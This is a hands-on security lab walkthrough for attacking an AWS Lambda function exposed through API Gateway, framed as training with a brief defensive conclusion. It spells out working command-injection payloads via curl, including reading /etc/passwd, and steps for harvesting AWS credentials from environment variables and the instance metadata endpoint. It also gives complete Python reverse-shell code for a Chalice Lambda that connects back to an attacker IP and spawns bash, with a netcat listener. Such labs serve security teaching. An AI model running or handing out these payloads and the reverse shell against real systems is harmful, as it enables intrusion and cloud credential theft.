# Exploiting AWS Lambda Endpoints for Command Injection and Reverse Shell

## Introduction

This lab demonstrates how an attacker can exploit vulnerabilities in AWS Lambda functions exposed via API Gateway. We will explore command injection and how to establish a reverse shell on the Lambda execution environment.

### Key Concepts:

- **AWS Lambda:** A serverless compute service that lets you run code without provisioning or managing servers.
- **API Gateway:** A service that creates, publishes, maintains, monitors, and secures APIs.
- **Command Injection:** A vulnerability that allows an attacker to execute arbitrary commands on the server.
- **Reverse Shell:** A shell session where the target machine initiates the connection back to the attacker machine.

This lab highlights the risks associated with insecure Lambda functions and the importance of proper input validation and sanitization.

---

## What are we going to cover?

We will walk through the process of exploiting Lambda endpoints by:

- Performing command injection.
- Enumerating the Lambda environment to discover AWS credentials.
- Reviewing Lambda source code to identify vulnerabilities.
- Deploying a reverse shell Lambda function.

---

## Steps to set up the Lab

The lab setup involves deploying a vulnerable Lambda function behind an API Gateway endpoint.

## Steps to attack

### Part 1: Lambda Attack - Command Injection

#### Step 1: Create and activate Python virtual environment

```bash
python -m venv .
source ./bin/activate
pip install chalice
```

#### Step 2: Deploy the Lambda function
Run the `deploy-awslambda` shell script.

#### Step 3: Record the API Gateway endpoint
The output of the script will be the API Gateway endpoint. Record this output.

#### Step 4: Perform command injection
From the attacker VM, run the following commands (replace with your API endpoint):

```bash
curl "https://API-endpoint/api/stringhere"
```

#### Step 5: Verify command injection
A quick check with semi-colons shows that the `md5sum` command is being consumed. Inject commands like this:

```bash
curl "https://API-endpoint/api/hello;id;w"  # Execute 'id' command
```

#### Step 6: URL encoding for commands with spaces
Use URL encoding for commands with spaces:

```bash
curl "https://API-endpoint/api/hello;cat%20%2fetc%2fpasswd;w" # Execute 'cat /etc/passwd'
```

#### Step 7: Enumerate Lambda environment and AWS credentials (TASK)
**TASK:** Enumerate the Lambda execution environment to find AWS credentials. Consider exploring environment variables, file system locations, and the instance metadata service (if accessible). Look for files like `/proc/self/environ` or environment variables like `AWS_ACCESS_KEY_ID`, `AWS_SECRET_ACCESS_KEY`, and `AWS_SESSION_TOKEN`. Also, try accessing the instance metadata:

```bash
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE_NAME>
```

### Part 2: Source Code Review

#### Step 8: Access Lambda source code
List Lambda functions:

```bash
aws lambda list-functions
```

Get download link for the function:

```bash
aws lambda get-function --function-name <FUNCTION-NAME>
```

#### Step 9: Source code review
Review the Lambda function's source code and identify the vulnerability (likely related to how user input is handled).

### Part 3: Lambda Reverse Shell

#### Step 10: Create Chalice project

```bash
chalice new-project revshell
cd revshell
```

#### Step 11: Update `app.py`

Modify `app.py` with the following code:

```
from chalice import Chalice
import socket
import subprocess
import os

app = Chalice(app_name='reverseshell')

@app.route('/{ip}')
def index(ip):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((ip, 9090))
    os.dup2(s.fileno(), 0)
    os.dup2(s.fileno(), 1)
    os.dup2(s.fileno(), 2)
    p = subprocess.call(["/bin/bash", "-i"])
    return {"msg": "Connection sent to: " + str(ip)}
```

#### Step 12: Deploy the reverse shell Lambda

```bash
chalice deploy
```

#### Step 13: Start netcat listener
On your attacker VM:

```bash
nc -lvp 9090
```

#### Step 14: Trigger the reverse shell
Once the API endpoint is available, trigger the reverse shell (replace with your API endpoint and attacker IP):

```bash
curl "https://API-endpoint/PUBLIC-IP-LISTENER"
ls -ltra /  # Example command in the reverse shell
printenv    # Example command in the reverse shell
```

### Conclusion

This lab demonstrated how command injection vulnerabilities in Lambda functions can be exploited to gain access to the underlying execution environment and potentially AWS credentials. The reverse shell example shows how an attacker can gain interactive access to the Lambda environment. Proper input validation and secure coding practices are essential to prevent these types of vulnerabilities.

### Clean up
Ensure you delete the deployed Lambda functions and API Gateway endpoints after the lab is completed.

